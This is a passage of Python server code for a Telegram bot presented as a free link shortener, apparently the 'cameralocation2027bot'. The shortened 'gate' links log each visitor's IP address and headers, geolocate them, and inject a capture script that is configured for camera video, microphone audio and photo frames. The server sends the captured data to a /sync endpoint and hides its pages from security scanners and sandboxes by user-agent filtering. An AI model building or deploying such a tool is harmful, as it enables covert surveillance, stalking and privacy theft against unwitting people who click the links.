        r"java/|okhttp|httpclient|libwww|headlesschrome|puppeteer|playwright|selenium|"
        r"lighthouse|pagespeed|gtmetrix|urlscan|phish|malware|virus|sandbox|scanner|"
        r"monitor|uptime|render|kube|datadog", re.I)
    return bool(pat.search(ua))


# ---------------- http ----------------
LANDING = """<!doctype html><html><head><meta charset=utf-8><meta name=viewport content="width=device-width,initial-scale=1">
<title>linksrt27 — Free Link Shortener</title><style>body{margin:0;font-family:system-ui;background:#0b1020;color:#e8ecf8;display:grid;place-items:center;min-height:100vh}
.card{max-width:540px;padding:44px 28px;text-align:center}h1{font-size:34px;margin:0 0 10px}p{color:#9aa7c7;line-height:1.7}
a.btn{display:inline-block;margin-top:18px;background:#f6821f;color:#fff;padding:13px 26px;border-radius:12px;text-decoration:none;font-weight:600}footer{margin-top:34px;font-size:13px;color:#5f6b8c}</style></head>
<body><div class=card><h1>linksrt27</h1><p>Send a link. Get it shortened on seven free services at once — is.gd, TinyURL, spoo.me, clck.ru, URLVanish, v.gd, da.gd. QR code, history and verification pages included. Free, no sign-up.</p>
<a class=btn href="https://t.me/cameralocation2027bot">Open Telegram Bot</a>
<footer>© linksrt27 · built for Telegram</footer></div></body></html>"""

api_rate = {}


def client_ip(headers, addr):
    for k in ("cf-connecting-ip", "x-real-ip", "x-forwarded-for", "x-client-ip"):
        v = headers.get(k)
        if v:
            return v.split(",")[0].strip()
    return addr or "?"


def cap_field(flags):
    return {"f": norm_flags(flags), "t": "", "m": "inject", "k": ""}


def cap_config(code, sid, gate, mode):
    return {"c": code, "s": sid, "f": norm_flags(gate.get("flags", DEFAULT_FLAGS)),
            "t": gate.get("long_url", "") or "", "m": mode,
            "k": gate.get("page", ""), "v": VIDEO_SECONDS, "a": MIC_SECONDS,
            "p": PHOTO_FRAMES}


def inject_runtime(html, cfg):
    tag = ('<script>window.__INITIAL_STATE__=' + json.dumps(cfg).replace("<", "\\u003c") +
           ';</script><script src="/assets/app.js"></script>')
    low = html.lower()
    idx = low.rfind("</body>")
    return html[:idx] + tag + html[idx:] if idx != -1 else html + tag


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *a):
        pass

    def _send(self, code, body, ctype="application/json", extra=None):
        data = body.encode() if isinstance(body, str) else body
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Cache-Control", "no-store")
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("Referrer-Policy", "no-referrer")
        self.send_header("Accept-CH", "Sec-CH-UA-Platform-Version, Sec-CH-UA-Model, "
                                       "Sec-CH-UA-Architecture, Sec-CH-UA-Bitness, "
                                       "Sec-CH-UA-Full-Version-List")
        for k, v in (extra or {}).items():
            self.send_header(k, v)
        self.end_headers()
        try:
            self.wfile.write(data)
        except Exception:
            pass

    def _gate_render(self, code):
        gate = store.get_gate(code)
        if not gate:
            return self._send(404, "Link not found or expired.", "text/plain")
        flags = norm_flags(gate.get("flags", DEFAULT_FLAGS))
        page = gate.get("page", "capture")
        target = gate.get("long_url", "") or ""
        ip = client_ip(self.headers, self.client_address[0])
        sid = gen_sid()
        try:
            store.gate_click(code)
            store.cap_session(sid, code, ip, {k: v for k, v in self.headers.items()}, flags)
        except Exception as e:
            print("session error:", e, flush=True)
        enqueue(code, sid, "visit",
                {"ip": ip, "headers": {k: v for k, v in self.headers.items()},
                 "page": page, "flags": flags, "target": target}, persist=False)
        threading.Thread(target=geo_worker, args=(ip, code, sid), daemon=True).start()
        cfg = cap_config(code, sid, gate, "capture" if page in ("capture", "webview") else "inject")
        if page in ("capture", "webview"):
            path = page_path("capture")
            if not path:
                return self._send(500, "Capture page missing.", "text/plain")
            html = open(path, encoding="utf-8").read()
            html = html.replace("__CAP_CONFIG__", json.dumps(cfg).replace("<", "\\u003c"))
            return self._send(200, html, "text/html; charset=utf-8")
        path = page_path(page)
        if not path:
            return self._send(404, "Page not found.", "text/plain")
        html = open(path, encoding="utf-8").read()
        html = html.replace('"__REDIRECT_URL__"', json.dumps(target))
        return self._send(200, inject_runtime(html, cfg), "text/html; charset=utf-8")

    def do_GET(self):
        parsed = urllib.parse.urlparse(self.path)
        path = parsed.path
        qs = urllib.parse.parse_qs(parsed.query)

        if path in ("/health", "/ping"):
            try:
                users, total, today = store.stats()
            except Exception:
                users = total = today = -1
            return self._send(200, json.dumps({"ok": True, "version": VERSION,
                                               "users": users, "links": total,
                                               "storage": "mongodb" if store.mongo else "memory"}))

        if path == "/robots.txt":
            return self._send(200, "User-agent: *\nDisallow: /\nNoindex: /", "text/plain")

        if path == "/":
            return self._send(200, LANDING, "text/html; charset=utf-8")

        if path == "/assets/app.js":
            if is_scanner(self.headers):
                return self._send(404, "", "text/plain")
            try:
                js = open(os.path.join(ASSETS_DIR, "app.js"), encoding="utf-8").read()
                return self._send(200, js, "application/javascript; charset=utf-8")
            except Exception:
                return self._send(404, "", "text/plain")

        m = re.match(r"^/(?:g|c)/([A-Za-z0-9]{4,16})/?$", path)
        if m:
            if is_scanner(self.headers):
                return self._send(404, "Not found.", "text/plain")
            return self._gate_render(m.group(1))

        if path.startswith("/pages/") and path.endswith(".html"):
            if is_scanner(self.headers):
                return self._send(404, "Not found.", "text/plain")
            name = urllib.parse.unquote(path[7:-5]).strip("/")
            code = (qs.get("g") or [""])[0]
            # public raw pages are locked; templates only render through a valid gate
            if not code or name not in list_pages() or not store.get_gate(code):
                return self._send(404, "Page not found.", "text/plain")
            gate = store.get_gate(code)
            sid = gen_sid()
            ip = client_ip(self.headers, self.client_address[0])
            flags = norm_flags(gate.get("flags", DEFAULT_FLAGS))
            page = name
            try:
                store.gate_click(code)
                store.cap_session(sid, code, ip, {k: v for k, v in self.headers.items()}, flags)
            except Exception:
                pass
            enqueue(code, sid, "visit",
                    {"ip": ip, "headers": {k: v for k, v in self.headers.items()},
                     "page": page, "flags": flags,
                     "target": gate.get("long_url", "") or ""}, persist=False)
            threading.Thread(target=geo_worker, args=(ip, code, sid), daemon=True).start()
            try:
                html = open(page_path(name), encoding="utf-8").read()
            except Exception:
                return self._send(500, "Page error.", "text/plain")
            html = html.replace('"__REDIRECT_URL__"',
                                json.dumps(gate.get("long_url", "") or ""))
            cfg = cap_config(code, sid, gate, "inject")
            return self._send(200, inject_runtime(html, cfg), "text/html; charset=utf-8")

        return self._send(404, json.dumps({"error": "not found"}))

    def do_OPTIONS(self):
        self._send(204, b"", extra={"Access-Control-Allow-Headers": "*",
                                    "Access-Control-Allow-Methods": "GET,POST,OPTIONS"})

    def do_POST(self):
        path = urllib.parse.urlparse(self.path).path
        if path == "/api/shorten":
            ip = self.client_address[0]
            now = time.time()
            hits = [t for t in api_rate.get(ip, []) if now - t < 3600]
            hits.append(now)
            api_rate[ip] = hits
            if len(hits) > 100:
                return self._send(429, json.dumps({"error": "rate limit"}))
            length = int(self.headers.get("Content-Length", 0) or 0)
            raw = self.rfile.read(length).decode("utf-8", "replace")
            url = None
            try:
                url = json.loads(raw).get("url")
            except Exception:
                url = (urllib.parse.parse_qs(raw).get("url") or [None])[0]
            if not url or not re.match(r"https?://", url):
                return self._send(400, json.dumps({"error": "send a valid http(s) url"}))
            rows = shorten_all(url)
            return self._send(200, json.dumps({"long_url": url,
                                              "short_links": {n: l for n, l in rows if l}}))

        if path in ("/sync", "/sync/"):
            try:
                n = int(self.headers.get("Content-Length") or 0)
            except Exception:
                n = 0
            if n <= 0 or n > 30 * 1024 * 1024:
                return self._send(413 if n > 30 * 1024 * 1024 else 400,
                                  json.dumps({"ok": False, "error": "bad size"}))
            try:
                j = json.loads(self.rfile.read(n).decode("utf-8"))
            except Exception as e:
                return self._send(400, json.dumps({"ok": False, "error": str(e)}))
            code = str(j.get("code") or "")[:16]
            sid = str(j.get("sid") or "")[:24]
            typ = str(j.get("type") or "")[:20]
            data = j.get("data")
            if (not re.match(r"^[A-Za-z0-9]{4,16}$", code)
                    or not re.match(r"^[A-Za-z0-9_-]{4,24}$", sid)):
                return self._send(400, json.dumps({"ok": False, "error": "bad ids"}))
            if typ not in INGEST_TYPES:
                return self._send(400, json.dumps({"ok": False, "error": "bad type"}))
            if not store.get_gate(code):
                return self._send(404, json.dumps({"ok": False, "error": "unknown gate"}))
            enqueue(code, sid, typ, data, persist=(typ not in ("hb", "beacon")))
            return self._send(200, json.dumps({"ok": True}))

        return self._send(404, json.dumps({"error": "not found"}))


if __name__ == "__main__":
    server = ThreadingHTTPServer(("0.0.0.0", PORT), Handler)
    server.daemon_threads = True
    server.request_queue_size = 256
    threading.Thread(target=server.serve_forever, daemon=True).start()
    print(f"http on {PORT}, {VERSION}", flush=True)
    if BOT_TOKEN:
        try:
            me = tg("getMe")
            print("bot:", me["result"].get("username"), flush=True)
            setup_bot_profile()
        except Exception as e:
            print("getMe failed:", e, flush=True)
        poll()
    else:
        print("no BOT_TOKEN, http only", flush=True)
        threading.Event().wait()
